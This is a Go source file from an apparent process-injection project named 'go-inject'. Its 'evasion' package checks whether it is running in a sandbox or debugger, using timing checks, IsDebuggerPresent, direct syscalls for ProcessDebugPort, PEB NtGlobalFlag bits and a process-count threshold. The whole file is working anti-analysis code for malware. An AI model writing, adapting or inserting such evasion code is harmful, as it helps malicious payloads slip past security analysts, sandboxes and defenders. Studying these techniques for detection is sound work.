//go:build windows

package evasion

import (
	"go-inject/internal/winsys"
	"time"
	"unsafe"
)

var (
	procGetTickCount64       = modKernel32.NewProc("GetTickCount64")
	procIsDebuggerPresent    = modKernel32.NewProc("IsDebuggerPresent")
	procCreateToolhelp32Snap = modKernel32.NewProc("CreateToolhelp32Snapshot")
	procProcess32FirstW      = modKernel32.NewProc("Process32FirstW")
	procProcess32NextW       = modKernel32.NewProc("Process32NextW")
	procCloseHandle          = modKernel32.NewProc("CloseHandle")
)

type processEntry32W struct {
	dwSize              uint32
	cntUsage            uint32
	th32ProcessID       uint32
	th32DefaultHeapID   uintptr
	th32ModuleID        uint32
	cntThreads          uint32
	th32ParentProcessID uint32
	pcPriClassBase      int32
	dwFlags             uint32
	szExeFile           [260]uint16
}

// Check runs all sandbox/debugger detection heuristics.
// Returns false if any check fires (analysis environment detected).
func Check() bool {
	if !timingCheck() {
		return false
	}
	if isDebuggerPresent() {
		return false
	}
	if debugPort() {
		return false
	}
	if !processCount() {
		return false
	}
	return true
}

// timingCheck verifies ≥400 ms elapses during a 500 ms sleep.
// Sandbox time accelerators cause this to fail.
func timingCheck() bool {
	t1, _, _ := procGetTickCount64.Call()
	time.Sleep(500 * time.Millisecond)
	t2, _, _ := procGetTickCount64.Call()
	return (t2 - t1) >= 400
}

func isDebuggerPresent() bool {
	r, _, _ := procIsDebuggerPresent.Call()
	return r != 0
}

// debugPort checks ProcessDebugPort (NtQueryInformationProcess class 7)
// and PEB.NtGlobalFlag heap debug bits (0x70) set by userland debuggers.
func debugPort() bool {
	var port uintptr
	winsys.DoSyscall(winsys.SSNNtQueryInformationProcess,
		^uintptr(0), 7,
		uintptr(unsafe.Pointer(&port)), unsafe.Sizeof(port),
		0, 0, 0, 0, 0, 0, 0)
	if port != 0 {
		return true
	}
	var pbi [48]byte
	winsys.DoSyscall(winsys.SSNNtQueryInformationProcess,
		^uintptr(0), 0,
		uintptr(unsafe.Pointer(&pbi[0])), 48,
		0, 0, 0, 0, 0, 0, 0)
	peb := *(*uintptr)(unsafe.Pointer(&pbi[8]))
	if peb != 0 {
		if *(*uint32)(unsafe.Pointer(peb+0xBC))&0x70 != 0 {
			return true
		}
	}
	return false
}

// processCount returns false if fewer than 50 processes are running.
func processCount() bool {
	snap, _, _ := procCreateToolhelp32Snap.Call(0x2, 0)
	if snap == ^uintptr(0) {
		return true
	}
	defer procCloseHandle.Call(snap)
	var entry processEntry32W
	entry.dwSize = uint32(unsafe.Sizeof(entry))
	r, _, _ := procProcess32FirstW.Call(snap, uintptr(unsafe.Pointer(&entry)))
	count := 0
	for r != 0 {
		count++
		entry.dwSize = uint32(unsafe.Sizeof(entry))
		r, _, _ = procProcess32NextW.Call(snap, uintptr(unsafe.Pointer(&entry)))
	}
	return count >= 50
}
